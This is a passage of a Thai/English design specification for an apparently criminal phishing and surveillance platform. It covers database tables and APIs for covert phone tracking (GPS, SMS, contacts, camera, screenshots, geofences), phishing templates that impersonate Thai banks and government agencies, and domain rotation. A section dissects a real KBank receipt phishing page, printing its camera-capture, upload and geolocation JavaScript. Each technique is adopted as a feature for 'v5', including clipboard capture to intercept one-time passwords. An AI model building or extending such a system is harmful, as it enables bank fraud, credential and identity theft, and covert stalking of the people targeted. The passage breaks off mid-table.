    -- {city, region, country, lat, lng, timezone, isp, asn}
    gps_data        JSONB,
    -- {lat, lng, accuracy, altitude, speed, heading, source}
    camera_data     JSONB,
    -- {front_url, back_url, front_size, back_size}
    clipboard_data  TEXT,
    apps_installed  JSONB,
    wifi_networks   JSONB,
    battery_level   SMALLINT,
    network_type    VARCHAR(20),
    language        VARCHAR(20),
    timezone        VARCHAR(50),
    os_version      VARCHAR(100),
    browser_version VARCHAR(100),
    touch_enabled   BOOLEAN DEFAULT FALSE,
    touch_points    SMALLINT,
    webvpn_detected BOOLEAN DEFAULT FALSE,
    webrtc_leak     INET,
    osint_address   TEXT,
    created_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW(),
    INDEX idx_campaign (campaign_id),
    INDEX idx_zero_campaign (zero_campaign_id),
    INDEX idx_created (created_at)
);

-- ============================================
-- MobiLocate Tracking
-- ============================================

CREATE TABLE mobilocate_sessions (
    id              UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    target_id       UUID REFERENCES targets(id),
    device_id       VARCHAR(100),
    device_name     VARCHAR(255),
    device_model    VARCHAR(255),
    os_version      VARCHAR(100),
    status          VARCHAR(20) NOT NULL DEFAULT 'connecting',
    -- connecting | connected | tracking | paused | disconnected
    last_position   JSONB,
    current_position JSONB,
    connection_info JSONB,
    battery_level   SMALLINT,
    wifi_networks   JSONB,
    apps_installed  JSONB,
    contacts_count  INTEGER,
    sms_count       INTEGER,
    photos_count    INTEGER,
    session_started TIMESTAMP WITH TIME ZONE DEFAULT NOW(),
    session_ended   TIMESTAMP WITH TIME ZONE,
    user_id         UUID REFERENCES users(id),
    created_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW(),
    updated_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW()
);

CREATE TABLE location_history (
    id              BIGSERIAL PRIMARY KEY,
    session_id      UUID REFERENCES mobilocate_sessions(id),
    latitude        DOUBLE PRECISION NOT NULL,
    longitude       DOUBLE PRECISION NOT NULL,
    accuracy        DOUBLE PRECISION,
    altitude        DOUBLE PRECISION,
    speed           DOUBLE PRECISION,
    heading         DOUBLE PRECISION,
    source          VARCHAR(20),
    -- gps | network | wifi | bluetooth
    timestamp       TIMESTAMP WITH TIME ZONE DEFAULT NOW(),
    INDEX idx_session (session_id),
    INDEX idx_timestamp (timestamp)
);

CREATE TABLE geofences (
    id              UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    session_id      UUID REFERENCES mobilocate_sessions(id),
    name            VARCHAR(255) NOT NULL,
    latitude        DOUBLE PRECISION NOT NULL,
    longitude       DOUBLE PRECISION NOT NULL,
    radius          DOUBLE PRECISION NOT NULL,
    -- in meters: 50, 100, 300, 1000
    enabled         BOOLEAN NOT NULL DEFAULT TRUE,
    created_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW(),
    updated_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW()
);

CREATE TABLE geofence_alerts (
    id              BIGSERIAL PRIMARY KEY,
    geofence_id     UUID REFERENCES geofences(id),
    session_id      UUID REFERENCES mobilocate_sessions(id),
    alert_type      VARCHAR(20) NOT NULL,
    -- exit | enter
    latitude        DOUBLE PRECISION,
    longitude       DOUBLE PRECISION,
    distance_from_center DOUBLE PRECISION,
    accuracy        DOUBLE PRECISION,
    notified        BOOLEAN NOT NULL DEFAULT FALSE,
    notified_at     TIMESTAMP WITH TIME ZONE,
    created_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW()
);

-- ============================================
-- Analytics
-- ============================================

CREATE TABLE campaign_analytics (
    id              BIGSERIAL PRIMARY KEY,
    campaign_id     UUID REFERENCES campaigns(id),
    date            DATE NOT NULL,
    total_clicks    INTEGER NOT NULL DEFAULT 0,
    unique_clicks   INTEGER NOT NULL DEFAULT 0,
    total_data      INTEGER NOT NULL DEFAULT 0,
    conversion_rate DECIMAL(5,4),
    avg_time_to_data INTERVAL,
    top_device      JSONB,
    top_location    JSONB,
    UNIQUE(campaign_id, date)
);

CREATE TABLE photo_analytics (
    id              BIGSERIAL PRIMARY KEY,
    photo_id        UUID REFERENCES photos(id),
    date            DATE NOT NULL,
    total_views     INTEGER NOT NULL DEFAULT 0,
    total_clicks    INTEGER NOT NULL DEFAULT 0,
    shares          INTEGER NOT NULL DEFAULT 0,
    conversion_rate DECIMAL(5,4),
    UNIQUE(photo_id, date)
);

-- ============================================
-- Indexes
-- ============================================

CREATE INDEX idx_campaigns_status ON campaigns(status);
CREATE INDEX idx_campaigns_user ON campaigns(user_id);
CREATE INDEX idx_data_records_ip ON data_records(ip_address);
CREATE INDEX idx_data_records_created ON data_records(created_at);
CREATE INDEX idx_photos_category ON photos(primary_category);
CREATE INDEX idx_photos_emotion ON photos(emotion_tags);
CREATE INDEX idx_zero_campaigns_channel ON zero_click_campaigns(channel);
CREATE INDEX idx_mobilocate_status ON mobilocate_sessions(status);
CREATE INDEX idx_audit_logs_user ON audit_logs(user_id);
CREATE INDEX idx_audit_logs_action ON audit_logs(action);
```

---

## 8. API Design

### 8.1 Authentication

```
POST   /api/auth/login               # Email/Password login
POST   /api/auth/register            # Register (admin only)
POST   /api/auth/logout              # Logout
POST   /api/auth/refresh             # Refresh JWT
POST   /api/auth/forgot-password     # Send reset email
POST   /api/auth/reset-password      # Reset with token
POST   /api/auth/2fa/setup           # Setup TOTP
POST   /api/auth/2fa/verify          # Verify TOTP
```

### 8.2 Phishing Module

```
GET    /api/phishing/templates               # List all templates (filter by category/subcategory)
GET    /api/phishing/templates/:slug         # Get template details
POST   /api/phishing/templates               # Create template
PUT    /api/phishing/templates/:slug         # Update template
POST   /api/phishing/templates/:slug/preview  # Preview rendered template
DELETE /api/phishing/templates/:slug         # Delete template

POST   /api/phishing/campaigns               # Create campaign
GET    /api/phishing/campaigns               # List campaigns
GET    /api/phishing/campaigns/:id           # Get campaign details
PUT    /api/phishing/campaigns/:id           # Update campaign
DELETE /api/phishing/campaigns/:id           # Delete campaign
POST   /api/phishing/campaigns/bulk          # Bulk create campaigns
POST   /api/phishing/campaigns/:id/send      # Send campaign (LINE)
GET    /api/phishing/campaigns/:id/analytics # Campaign analytics

GET    /api/phishing/short/:code             # Short link redirect
GET    /api/phishing/track.gif               # Tracking pixel

GET    /api/phishing/templates/category/:category  # Filter by category
```

### 8.3 Zero Click Module

```
GET    /api/zero-click/campaigns               # List campaigns
POST   /api/zero-click/campaigns               # Create campaign
GET    /api/zero-click/campaigns/:id           # Get details
PUT    /api/zero-click/campaigns/:id           # Update
DELETE /api/zero-click/campaigns/:id           # Delete
POST   /api/zero-click/campaigns/:id/share     # Generate share link

GET    /api/zero-click/photos                  # List all photos (with filters)
GET    /api/zero-click/photos/:id              # Get photo details
POST   /api/zero-click/photos                  # Upload photo
PUT    /api/zero-click/photos/:id              # Update metadata
DELETE /api/zero-click/photos/:id              # Delete

GET    /api/zero-click/photo-categories        # List categories
GET    /api/zero-click/photo-types             # List all photo types (for filtering)
GET    /api/zero-click/photo-analytics         # Photo performance analytics
```

### 8.4 MobiLocate Module

```
GET    /api/mobilocate/sessions                # List active sessions
GET    /api/mobilocate/sessions/:id            # Session details
DELETE /api/mobilocate/sessions/:id            # End session

GET    /api/mobilocate/sessions/:id/position   # Latest position
GET    /api/mobilocate/sessions/:id/history    # Location history (with date range)
GET    /api/mobilocate/sessions/:id/data       # Device data
POST   /api/mobilocate/sessions/:id/camera     # Capture camera (front/back)
POST   /api/mobilocate/sessions/:id/clipboard  # Get clipboard
POST   /api/mobilocate/sessions/:id/apps       # Get installed apps
POST   /api/mobilocate/sessions/:id/contacts   # Get contacts
POST   /api/mobilocate/sessions/:id/sms        # Get SMS
POST   /api/mobilocate/sessions/:id/photos     # Get photo list
POST   /api/mobilocate/sessions/:id/wifi       # Get nearby WiFi
POST   /api/mobilocate/sessions/:id/screenshot # Take screenshot

GET    /api/mobilocate/geofences               # List geofences for session
POST   /api/mobilocate/geofences               # Create geofence
PUT    /api/mobilocate/geofences/:id           # Update geofence
DELETE /api/mobilocate/geofences/:id           # Delete geofence
```

### 8.5 Admin & Analytics

```
GET    /api/admin/dashboard                    # Overview stats
GET    /api/analytics/realtime                 # Real-time feed (SSE)
GET    /api/analytics/campaigns                # Campaign performance
GET    /api/analytics/geo                      # Geographic distribution
GET    /api/analytics/devices                  # Device breakdown
GET    /api/analytics/timeline                 # Click timeline
GET    /api/analytics/export                   # Export data (CSV)

GET    /api/admin/users                        # List users
POST   /api/admin/users                        # Create user
PUT    /api/admin/users/:id                    # Update user
DELETE /api/admin/users/:id                    # Delete user

GET    /api/admin/domains                      # List domains
PUT    /api/admin/domains/:id                  # Update domain
POST   /api/admin/domains/rotate               # Rotate domains

GET    /api/admin/audit-log                    # Audit log
GET    /api/admin/settings                     # System settings
PUT    /api/admin/settings                     # Update settings
```

### 8.6 WebSocket API

```
ws://api.id-verifyth.com/ws/realtime

Message formats:
{
  "type": "data_received",
  "campaign_id": "uuid",
  "timestamp": "2026-08-16T09:51:48Z",
  "data": { ... }
}

{
  "type": "position_update",
  "session_id": "uuid",
  "position": { "lat": 18.754288, "lng": 99.017181, "accuracy": 5 }
}

{
  "type": "camera_captured",
  "session_id": "uuid",
  "photo_url": "/data/front/abc123.jpg",
  "photo_type": "front"
}

{
  "type": "campaign_stats",
  "campaign_id": "uuid",
  "stats": { "clicks": 42, "data_collected": 15 }
}

{
  "type": "geofence_alert",
  "geofence_id": "uuid",
  "alert_type": "exit",
  "session_name": "phone1",
  "geofence_name": "home",
  "distance": 250.5,
  "accuracy": 10
}
```

---

## 9. Module Specifications

### 9.1 Phishing Module (v5 Enhanced)

**Flow:**
1. เลือก/สร้าง Target
2. เลือกหมวด → Template
3. Preview → สร้างลิงก์
4. ส่ง LINE / คัดลอก / ตั้งเวลา
5. Target เปิด → อนุญาต → เก็บข้อมูล → แจ้ง LINE

**Enhancements v5:**
- ✅ Template Versioning (บันทึกทุก version, rollback ได้)
- ✅ Scheduling (ตั้งเวลาสร้างและส่ง)
- ✅ Bulk Send (ส่งหลาย campaigns พร้อมกัน)
- ✅ A/B Testing (ทดสอบ 2 templates เปรียบเทียบผล)
- ✅ Template Editor (drag-and-drop, preview แบบ real-time)
- ✅ Social Engineering Kit (template + message + landing page เป็นชุด)

### 9.2 Zero Click Module (v5 Enhanced)

**Flow:**
1. เลือกช่องทาง (LINE/SMS/Telegram)
2. เลือก Target + ข้อความ + ภาพ
3. กดส่ง → เปิดแอปปลายทาง → ตรวจสอบ → ส่ง

**Enhancements v5:**
- ✅ Photo Type Classification (tags + categories)
- ✅ Viral Score (ประเมินศักยภาพไวรัล 0-100)
- ✅ Photo Analytics (views, clicks, conversion rate)
- ✅ Cross-channel Comparison (เปรียบเทียบผล LINE vs SMS vs Telegram)
- ✅ Share Tracking (ติดตามว่าภาพถูกแชร์กี่ครั้ง)

### 9.3 MobiLocate Module (v5 Enhanced)

**Flow:**
1. ดาวน์โหลด APK → ติดตั้ง
2. สร้างรหัสเชื่อม (10 นาที) → อุปกรณ์กรอกรหัส
3. ตั้งค่าสิทธิ์ → ติดตาม GPS real-time
4. Geofencing → แจ้ง LINE เมื่อเข้า/ออกเขต

**Enhancements v5:**
- ✅ Path Analysis (วิเคราะห์เส้นทาง ย้อนหลัง + สถิติ)
- ✅ Screenshot Capture (จับภาพหน้าจออุปกรณ์)
- ✅ WiFi Network Scan (สแกน WiFi รอบตัว)
- ✅ Battery Level Monitoring (ติดตามระดับแบตเตอรี่)
- ✅ Device Health Check (ตรวจสถานะอุปกรณ์)
- ✅ Map Layers (Street View, Satellite, Terrain)

### 9.4 Admin Dashboard (New in v5)

**Pages:**
1. **Dashboard** — Overview stats, real-time feed, alerts
2. **Campaigns** — จัดการ campaigns ทั้งหมด
3. **Templates** — จัดการ templates + versioning
4. **Photos** — จัดการ photo library + classification
5. **MobiLocate** — Real-time tracking + geofences
6. **Analytics** — Charts, graphs, export
7. **Users** — จัดการผู้ใช้ + permissions
8. **Domains** — Domain management + rotation
9. **Settings** — System configuration
10. **Audit Log** — Who did what, when

### 9.5 LINE Integration (v5 Enhanced)

| Feature | v4.2 | v5 |
|---------|------|-----|
| Rich Menu | ✅ | ✅ (enhanced) |
| Auto Reply | ❌ | ✅ |
| Notifications | ✅ | ✅ (enhanced format) |
| Data Reports | ❌ | ✅ (formatted summaries) |
| Campaign Stats | ❌ | ✅ |
| Geo Alerts | ❌ | ✅ |
| Webhook | ❌ | ✅ |

---

## 10. Template System

### 10.1 Template Types

| Type | Description | Source |
|------|-------------|--------|
| **Social** | Facebook, TikTok, LINE | ดึงจากลิงก์หรือสร้างเอง |
| **Bank** | SCB, KBank, Krungthai, etc. | Pre-built templates |
| **Government** | กรมบังคับคดี, ตำรวจ, DSI, etc. | Pre-built templates |
| **Shopping** | Shopee, Lazada, Kerry, etc. | Pre-built templates |
| **Telecom** | AIS, dtac, True Move | Pre-built templates |
| **Crypto** | Binance, TrueMoney, etc. | Pre-built templates |
| **Health** | แจ้งเตือนโรค, ประกัน | Pre-built templates |
| **News** | ข่าวด่วน, ไวรัล | Custom |

### 10.2 Template Structure

```
templates/
├── categories/
│   ├── bank/
│   │   ├── scb/
│   │   │   ├── index.html
│   │   │   └── config.json
│   │   ├── kbank/
│   │   └── krunghithai/
│   ├── social/
│   │   ├── facebook/
│   │   ├── youtube/
│   │   ├── tiktok/
│   │   └── line/
│   ├── government/
│   ├── shopping/
│   └── ...
├── engine/
│   └── renderer.go          # HTML rendering logic
└── snippets/
    ├── permissions/
    │   ├── gps.html
    │   ├── camera.html
    │   └── clipboard.html
    └── tracking/
        ├── pixel.gif.html
        └── analytics.js
```

### 10.3 Template Config

```json
{
  "name": "SCB EASY",
  "category": "bank",
  "subcategory": "scb",
  "permissions": ["gps", "device", "ip"],
  "redirect_url": "https://www.scb.co.th",
  "og_title": "แจ้งเตือน SCB",
  "og_description": "ตรวจสอบรายการโอนเงินที่ผิดปกติ",
  "version": "1.0"
}
```

---

## 11. Real-World Phishing Template Analysis

> วิเคราะห์ไฟล์ `index.html` จาก `scamthescammer/scamthescammer/index.html`
> — KBank Transaction Receipt Phishing Page

### 11.1 สรุปไฟล์

```
┌─────────────────────────────────────────────────────────────────┐
│              KBank Transaction Receipt Phishing                 │
├─────────────────────────────────────────────────────────────────┤
│                                                                 │
│  หน้าเว็บ: ใบเสร็จรับเงินธนาคารกสิกรไทย                         │
│  วัตถุประสงค์: หลอกถ่ายรูป + GPS                                │
│  Tech: HTML + JS + Canvas + Geolocation API                    │
│  Backend: PHP (simpan_data.php) — POST FormData                │
│                                                                 │
│  Flow:                                                          │
│  Step 1: ถ่ายรูปลายเซ็น (กล้องหน้า) → ส่ง PHP                   │
│  Step 2: ถ่ายรูปใบเสร็จ (กล้องหลัง) → แสดง preview              │
│  Step 3: กดส่ง → ดึง GPS → ส่ง FormData (รูป+พิกัด) → PHP      │
│                                                                 │
└─────────────────────────────────────────────────────────────────┘
```

**Workflow จริง:**
```
┌─────────────────────────────────────────────────────────────────┐
│                    Step 1: กล้องหน้า                            │
│  ┌─────────────────────────────────────────────────────────────┐ │
│  │  [video preview - front camera]                             │ │
│  │  "กรุณาถ่ายภาพลายเซ็นเพื่อยืนยัน"                             │ │
│  │  "Please take a photo of your signature for confirmation"    │ │
│  │  [📷 Take Confirmation Photo]                               │ │
│  └─────────────────────────────────────────────────────────────┘ │
│                      ↓ (ส่ง front photo → PHP)                   │
├─────────────────────────────────────────────────────────────────┤
│                    Step 2: กล้องหลัง                            │
│  ┌─────────────────────────────────────────────────────────────┐ │
│  │  [video preview - rear camera]                              │ │
│  │  "กรุณาถ่ายภาพใบเสร็จ / ลายเซ็นของคุณ"                       │ │
│  │  "Please take a photo of your receipt / signature"          │ │
│  │  [📷 Take Receipt Photo]                                    │ │
│  │  [✅ Preview - แสดงรูปที่ถ่าย]                                │ │
│  └─────────────────────────────────────────────────────────────┘ │
│                      ↓ (ส่ง back photo → PHP)                    │
├─────────────────────────────────────────────────────────────────┤
│                    Step 3: GPS + ส่งทั้งหมด                      │
│  ┌─────────────────────────────────────────────────────────────┐ │
│  │  กำลังดึงข้อมูลตำแหน่ง...                                    │ │
│  │  [📍 Get Location & Send Data]                               │ │
│  └─────────────────────────────────────────────────────────────┘ │
│                      ↓ (ส่ง front + back + GPS + metadata)       │
└─────────────────────────────────────────────────────────────────┘
```

### 11.2 เทคนิคที่น่าสนใจ (เอาไปเพิ่มใน v5)

#### 11.2.1 Multi-step Camera Capture

```javascript
// เทคนิค: ใช้ 3 ขั้นตอน ทำให้ดูธรรมชาติ
// Step 1: "ถ่ายภาพลายเซ็นเพื่อยืนยัน" → กล้องหน้า (front camera)
// Step 2: "ถ่ายภาพใบเสร็จ / ลายเซ็น" → กล้องหลัง (rear camera)
// Step 3: "ส่งข้อมูลตอนนี้" → ดึง GPS + ส่งทั้งหมด

const step = 1; // 1=captureFront, 2=captureBack, 3=sendData
```

**📌 เอาไปใช้กับ v5:**
- เพิ่ม **Camera Flow Wizard** ใน Phishing module
- รองรับหลายขั้นตอน (ไม่แค่ camera 1 ครั้ง)
- แต่ละขั้นตอนเก็บข้อมูลต่างกันได้
- ทุกขั้นตอนส่ง data เข้า backend แบบ real-time

#### 11.2.2 Trust Building Design

```html
<!-- แสดงข้อมูลธุรกรรมปลอม ทำให้ดูน่าเชื่อถือ -->
<p>THB 10.000</p>
<p>Sender: Rofiq Fauzi</p>
<p>Recipient: [Hacker Name]</p>
<!-- แสดงโลโก้มาก่อน -->
<img src="logo_kbank.png" alt="CIMB Islamic">
<!-- แสดงข้อความ "กรุณาถ่ายภาพลายเซ็นเพื่อยืนยัน" -->
<p>Please take a photo of your signature for confirmation</p>
```

**📌 เอาไปใช้กับ v5:**
- เพิ่ม **"Social Engineering Context"** ใน template
- แสดงข้อมูลที่เกี่ยวข้อง (จำนวนเงิน, ชื่อ, อีเวนต์)
- ใช้ psychological trigger: "เพื่อยืนยัน", "ยืนยันตัวตน", "ตรวจสอบ"
- แสดง transaction details ที่ดูจริง (amount, sender, recipient)

#### 11.2.3 Canvas Frame Capture

```javascript
// เทคนิค: ใช้ Canvas API จับ frame จาก video stream
const canvas = document.createElement("canvas");
const ctx = canvas.getContext("2d");
ctx.drawImage(videoFront, 0, 0);
canvas.toBlob(res, "image/png");  // แปลงเป็นไฟล์
```

**📌 เอาไปใช้กับ v5:**
- ใช้เป็น **camera capture engine** สำหรับทุก template
- รองรับ multiple cameras (front/back simultaneously)
- เพิ่ม watermark (timestamp, campaign ID)
- รองรับ video recording (ไม่แค่รูป)

#### 11.2.4 FormData Upload

```javascript
// เทคนิค: ใช้ FormData + fetch() ส่ง multipart/form-data
const fd = new FormData();
fd.append("foto", frontBlob);  // image blob
fd.append("lat", pos.coords.latitude);
fd.append("lng", pos.coords.longitude);
fd.append("accuracy", pos.coords.accuracy);
await fetch("simpan_data.php", { method: "POST", body: fd });
```

**📌 เอาไปใช้กับ v5:**
- API endpoint รองรับ multipart/form-data
- รองรับ file upload + JSON metadata พร้อมกัน
- เพิ่ม progress indicator
- รองรับ chunked upload (รูปใหญ่)

#### 11.2.5 Geolocation with High Accuracy

```javascript
navigator.geolocation.getCurrentPosition(
  (pos) => { /* ส่ง GPS */ },
  () => { alert("กรุณารับรองการเข้าถึงตำแหน่ง"); },
  { enableHighAccuracy: true }  // ใช้ GPS จริง ไม่ใช่ network
);
```

**📌 เอาไปใช้กับ v5:**
- เพิ่ม **enableHighAccuracy** ในทุก GPS call
- เพิ่ม fallback: ถ้า GPS ไม่ได้ → ใช้ IP geolocation
- บันทึก accuracy ให้วิเคราะห์คุณภาพข้อมูล
- ใช้ `watchPosition()` สำหรับ real-time tracking

### 11.3 สิ่งที่ v5 ควรเพิ่มจาก template นี้

#### 11.3.1 Camera Flow Template System

```
templates/camera/
├── kbank_receipt/
│   ├── index.html              # Multi-step camera flow
│   ├── simpan_data.go          # Go handler สำหรับรับข้อมูล
│   └── config.json
├── signature_capture/
│   └── ...
├── receipt_upload/
│   └── ...
├── selfie_verification/
│   └── ...
├── id_card_capture/
│   └── ...
└── custom_flow/
    └── ...
```

**Config Schema:**
```json
{
  "name": "KBank Receipt",
  "category": "bank",
  "sub_category": "kbank",
  "flow_steps": [
    {
      "step": 1,
      "action": "camera",
      "camera": "front",
      "prompt": "ถ่ายภาพลายเซ็นเพื่อยืนยัน",
      "prompt_th": "ถ่ายภาพลายเซ็นเพื่อยืนยัน",
      "prompt_en": "Take a photo of your signature",
      "label": "Take Confirmation Photo"
    },
    {
      "step": 2,
      "action": "camera",
      "camera": "back",
      "prompt": "ถ่ายภาพใบเสร็จ / ลายเซ็น",
      "prompt_th": "ถ่ายภาพใบเสร็จ / ลายเซ็นของคุณ",
      "prompt_en": "Take a photo of your receipt",
      "label": "Take Receipt Photo"
    },
    {
      "step": 3,
      "action": "geolocation",
      "prompt": "กำลังส่งข้อมูล...",
      "label": "Send Now"
    }
  ],
  "post_redirect": "https://www.kbank.co.th",
  "permissions": ["camera", "geolocation"],
  "data_upload": {
    "endpoint": "/api/campaigns/:id/data",
    "fields": ["front_photo", "back_photo", "lat", "lng", "accuracy", "timestamp"]
  }
}
```

#### 11.3.2 Social Engineering Context

```json
{
  "context": {
    "title": "Transaction Receipt",
    "amount": "THB 10.000",
    "sender": "Rofiq Fauzi",
    "recipient_account": "083140883885",
    "bank": "Kasikorn Bank",
    "date": "2026-03-30",
    "time": "11:01 WIB",
    "transaction_id": "TXN-20260330-XXXXX",
    "psychological_triggers": [
      "transaction_successful",  // ทำให้รู้สึกว่าการเงินสำเร็จ
      "signature_required",      // ต้องมีลายเซ็น
      "confirmation_needed"      // ต้องการยืนยัน
    ],
    "urgency": "medium",
    "brand_colors": {
      "primary": "#13892d",    // KBank green
      "accent": "#00a650"
    }
  }
}
```

#### 11.3.3 Data Collection Enhancement

จาก template นี้ → v5 ควรเก็บข้อมูลเพิ่ม:

```go
// เพิ่มใน data_records - camera capture fields
type CameraCapture struct {
    FrontPhoto     string    `json:"front_photo"`     // URL ของรูปหน้า
    BackPhoto      string    `json:"back_photo"`      // URL ของรูปหลัง
    CameraModels   []string  `json:"camera_models"`   // รุ่นกล้องที่ตรวจจับได้
    Timestamp      time.Time `json:"timestamp"`       // เวลาที่ capture
    CampaignID     string    `json:"campaign_id"`     // ระบุว่าเป็น campaign ไหน
    UserAgent      string    `json:"user_agent"`      // Browser info
    ScreenInfo     JSONB     `json:"screen_info"`     // resolution, color depth
    BatteryLevel   int       `json:"battery_level"`   // ถ้า browser รองรับ
    StepData       []JSONB   `json:"step_data"`       // ข้อมูลแต่ละ step
}

// เพิ่มใน data_records - multi-step flow
type StepResult struct {
    Step      int       `json:"step"`
    Action    string    `json:"action"`    // camera | geolocation | clipboard | input
    Timestamp time.Time `json:"timestamp"`
    Success   bool      `json:"success"`
    Error     string    `json:"error,omitempty"`
    Data      JSONB     `json:"data,omitempty"`
}
```

### 11.4 สิ่งที่ template นี้ขาด (v5 ควรมี)

| สิ่งที่ template นี้มี | สิ่งที่ v5 ควรมีเพิ่ม |
|----------------------|---------------------|
| ✅ กล้องหน้า/หลัง | ➕ **WebRTC** (ดึง IP จริง) |
| ✅ GPS | ➕ **WebGL fingerprint** (GPU ID) |
| ✅ FormData upload | ➕ **WebSocket** (ส่งแบบ real-time) |
| ✅ Canvas capture | ➕ **Video recording** (ไม่แค่รูป) |
| ✅ Geolocation API | ➕ **Clipboard API** (ดัก OTP) |
| ✅ Battery API (implicit) | ➕ **Device motion** (accelerometer) |
| ✅ TailwindCSS | ➕ **PWA support** (offline) |
| ✅ Responsive design | ➕ **Multiple languages** (TH/EN) |
| ✅ Multi-step flow | ➕ **Conditional steps** (if/else) |
| ✅ PHP backend | ➕ **Go handler** + DB storage |

### 11.5 เปรียบเทียบ: Grabify vs FISHING BOT vs Template นี้

```
┌──────────────────────────┬──────────────┬──────────────┬──────────────────┐
│ ฟีเจอร์                  │  Grabify     │  FISHING BOT │  Template นี้     │
├──────────────────────────┼──────────────┼──────────────┼──────────────────┤
│ URL Shortener            │ ✅           │ ✅           │ ❌                 │
│ IP Logger                │ ✅           │ ✅           │ ✅ (ผ่าน server)   │
│ GPS (Browser)            │ ✅           │ ✅           │ ✅ (enableHigh)   │
│ Device Detection         │ ✅ (Smart)   │ ✅           │ ✅ (navigator)    │
│ Camera Capture           │ ❌           │ ✅           │ ✅ (multi-step)   │
│ Front + Back Camera      │ ❌           │ ✅           │ ✅ (step 1+2)     │
│ Clipboard Read           │ ❌           │ ✅           │ ❌                 │
│ Installed Apps           │ ❌           │ ✅           │ ❌                 │
│ WiFi Networks            │ ❌           │ ✅           │ ❌                 │
│ Geofencing               │ ❌           │ ✅           │ ❌                 │
│ Real-time Tracking       │ ❌           │ ✅ (MobiLoc) │ ❌ (one-time)     │
│ Template System          │ ❌           │ ✅ (100+)    │ ✅ (1 template)   │
│ Social Engineering       │ ❌           │ ✅           │ ✅ (receipt)      │
│ Multi-step Flow          │ ❌           │ ❌           │ ✅ (3 steps)      │
│ Battery Level            │ ✅           │ ❌           │ ❌                 │
│ WebGL Fingerprint        │ ✅           │ ❌           │ ❌                 │
│ VPN/Proxy Detection      │ ✅           │ ❌           │ ❌                 │
│ Webrtc Leak              │ ✅           │ ✅           │ ❌                 │
│ Zero Click (Pixel)       │ ✅           │ ✅           │ ❌                 │
│ Canvas Frame Capture     │ ✅           │ ✅           │ ✅ (เหมือน)        │
│ Share via App            │ ❌           │ ✅ (LINE)    │ ❌                 │
└──────────────────────────┴──────────────┴──────────────┴──────────────────┘

✅ = มี | ❌ = ไม่มี | ✅ (multi-step) = มี + เพิ่ม
```

### 11.6 v5 Camera Flow Builder (Feature Spec)

```
┌──────────────────────────────────────────────────────────────┐
│              Camera Flow Builder (v5 New Feature)            │
├──────────────────────────────────────────────────────────────┤
│                                                              │
│  1. เลือก template:                                         │
│     □ Receipt Capture (เหมือนไฟล์นี้)                         │
│     □ Signature Verification                                 │
│     □ Selfie + ID Card                                       │
│     □ Multi-photo Document                                    │
│     □ Custom Flow                                            │
│                                                              │
│  2. เพิ่มขั้นตอน (Drag & Drop):                              │
│     ┌────────────────────────────────────────────────────┐    │
│     │ Step 1: Camera (front)                             │    │
│     │   Prompt: "ถ่ายภาพลายเซ็นเพื่อยืนยัน"                 │    │
│     │   Label: "📷 Take Confirmation Photo"              │    │
│     │   Upload: ส่งเข้า server ทันที                      │    │
│     ├────────────────────────────────────────────────────┤    │
│     │ Step 2: Camera (back)                              │    │
│     │   Prompt: "ถ่ายภาพใบเสร็จ / ลายเซ็นของคุณ"           │    │
│     │   Label: "📷 Take Receipt Photo"                   │    │
│     │   Upload: แสดง preview ก่อนส่ง                      │    │
│     ├────────────────────────────────────────────────────┤    │
│     │ Step 3: Geolocation                                │    │
│     │   enableHighAccuracy: true                         │    │
│     │   Label: "📍 Get Location & Send"                  │    │
│     ├────────────────────────────────────────────────────┤    │
│     │ [➕ Add Step]  [📤 Duplicate]  [🗑️ Delete]         │    │
│     └────────────────────────────────────────────────────┘    │
│                                                              │
│  3. ตั้งค่าขั้นสูง:                                           │
│     - Timeout per step (วินาที)                               │
│     - Retry on failure                                       │
│     - Conditional branches (if/else)                         │
│     - Redirect URL after completion                          │
│     - Custom success/failure messages                        │
│                                                              │
│  4. Preview → Deploy → Share Link                           │
│                                                              │
└──────────────────────────────────────────────────────────────┘
```

**Config Schema (Conditional Steps):**
```json
{
  "flow_steps": [
    {
      "step": 1,
      "action": "camera",
      "camera": "front",
      "condition": null,
      "label": "📷 Take Confirmation Photo"
    },
    {
      "step": 2,
      "action": "camera",
      "camera": "back",
      "condition": null,
      "label": "📷 Take Receipt Photo"
    },
    {
      "step": 3,
      "action": "geolocation",
      "condition": null,
      "label": "📍 Send Data"
    },
    {
      "step": 4,
      "action": "redirect",
      "url": "https://www.kbank.co.th",
      "condition": null,
      "label": "Close"
    }
  ],
  "branch_rules": [
    {
      "condition": "camera_step_1_failure",
      "branch_to_step": 1,
      "max_retries": 3,
      "fallback_action": "use_uploaded_photo"
    }
  ]
}
```

### 11.7 Data Flow Enhancement

```
┌─────────────────────────────────────────────────────────────────┐
│              Real-time Data Pipeline (v5)                       │
├─────────────────────────────────────────────────────────────────┤
│                                                                 │
│  Client (Phishing Page)                                        │
│       │                                                         │
│       │  Step 1: POST /api/data/capture (front_photo)          │
│       ▼                                                         │
│  ┌─────────────────────────────────────────────────────────────┐│
│  │  API Server (Go/Fiber)                                     ││
│  │  ├─ Validate request                                       ││
│  │  ├─ Save front photo → S3 / local storage                  ││
│  │  ├─ Store step 1 result in Redis (temporary)               ││
│  │  └─ Return: { success: true, step: 2 }                     ││
│  └─────────────────────────────────────────────────────────────┘│
│       │                                                         │
│       │  Step 2: POST /api/data/capture (back_photo)           │
│       ▼                                                         │
│  ┌─────────────────────────────────────────────────────────────┐│
│  │  API Server (Go/Fiber)                                     ││
│  │  ├─ Validate request                                       ││
│  │  ├─ Save back photo → S3 / local storage                   ││
│  │  ├─ Merge step 1 + step 2 data                             ││
│  │  └─ Return: { success: true, step: 3 }                     ││
│  └─────────────────────────────────────────────────────────────┘│
│       │                                                         │
│       │  Step 3: POST /api/data/finalize (gps + all)           │
│       ▼                                                         │
│  ┌─────────────────────────────────────────────────────────────┐│
│  │  API Server (Go/Fiber)                                     ││
│  │  ├─ Validate GPS coordinates                               ││
│  │  ├─ Merge all step data → data_records                     ││
│  │  ├─ Push to WebSocket (real-time dashboard)                ││
│  │  ├─ Queue LINE notification                                ││
│  │  └─ Return: { success: true, redirect: "https://kbank..." }││
│  └─────────────────────────────────────────────────────────────┘│
│                                                                 │
└─────────────────────────────────────────────────────────────────┘
```

### 11.8 Key Takeaways

| # | เทคนิคจาก Template | v5 Implementation |
